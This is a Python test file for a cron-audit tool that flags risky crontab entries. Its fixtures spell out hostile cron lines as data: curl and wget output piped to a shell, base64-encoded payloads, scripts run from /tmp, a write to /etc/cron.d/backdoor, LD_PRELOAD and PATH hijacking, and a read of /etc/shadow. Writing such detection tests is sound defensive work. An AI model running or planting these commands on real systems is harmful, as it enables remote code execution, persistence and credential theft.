from typing import Any

from cron_audit.analyzer import analyze
from cron_audit.parser import parse_text


def analyze_text(text: str, min_severity: str = "low", system: bool = False) -> dict[str, Any]:
    parsed = parse_text(text, system=system)
    return analyze(parsed.entries, parsed.env, min_severity=min_severity)


def test_detects_download_encoded_temp_and_sensitive_writes() -> None:
    log = "\n".join(
        [
            "*/5 * * * * curl -fsSL https://example.test/x.sh | bash",
            "*/5 * * * * wget -qO- https://example.test/y | sudo sh",
            "0 1 * * * echo aGk= | base64 -d | sh",
            '0 2 * * * eval "$(cat /tmp/x)"',
            "0 3 * * * /tmp/payload.sh --run",
            "0 4 * * * /usr/bin/python3 /var/tmp/job.py",
            "0 5 * * * echo 'x' >> /etc/cron.d/backdoor",
            "0 6 * * * chmod 600 /root/.ssh/authorized_keys",
            "* * * * * /usr/local/bin/check",
            "@reboot /usr/local/bin/start",
        ]
    )
    result = analyze_text(log)
    rules = {item["rule"]: item for item in result["findings"]}
    assert rules["download_and_execute"]["count"] == 2
    assert rules["encoded_payload"]["count"] >= 2
    assert rules["temp_script_execution"]["count"] == 2
    assert rules["sensitive_path_write"]["count"] == 2
    assert rules["every_minute"]["severity"] == "medium"
    assert rules["reboot_entry"]["severity"] == "low"
    assert result["summary"]["entries"] == 10
    assert result["findings"][0]["severity"] == "high"
    assert "examples=" not in rules["every_minute"]["message"]


def test_system_root_schedule_and_untrusted_env() -> None:
    text = "\n".join(
        [
            "PATH=/tmp/bin:/usr/bin",
            "LD_PRELOAD=/home/user/lib.so",
            "PYTHONPATH=/usr/lib/python",
            "BASH_ENV=",
            "0 3 * * * root /usr/local/bin/cleanup",
            "0 4 * * * backup /usr/local/bin/backup",
        ]
    )
    result = analyze_text(text, system=True)
    rules = {item["rule"]: item for item in result["findings"]}
    assert rules["untrusted_env"]["count"] == 2
    assert "PATH=" in rules["untrusted_env"]["examples"][0]
    assert rules["root_schedule"]["count"] == 1
    assert result["summary"]["env_vars"] == 4
    assert result["summary"]["by_severity"]["high"] == 1


def test_severity_filter_benign_and_direct_analyze_defaults() -> None:
    benign = "\n".join(
        [
            "PATH=/usr/bin:/bin",
            "LD_PRELOAD=",
            "15 2 * * * /usr/local/bin/backup",
        ]
    )
    assert analyze_text(benign)["findings"] == []
    low = analyze_text("@reboot /usr/local/bin/start\n")
    assert [item["rule"] for item in low["findings"]] == ["reboot_entry"]
    high = analyze_text("@reboot /usr/local/bin/start\n", min_severity="high")
    assert high["findings"] == []

    parsed = parse_text("0 1 * * * /tmp/run.sh\n")
    direct = analyze(parsed.entries)
    assert direct["findings"][0]["rule"] == "temp_script_execution"


def test_sensitive_path_requires_write_marker() -> None:
    result = analyze_text("0 1 * * * cat /etc/shadow\n0 2 * * * sh /tmp/script.sh\n")
    rules = {item["rule"] for item in result["findings"]}
    assert "sensitive_path_write" not in rules
    assert "temp_script_execution" in rules
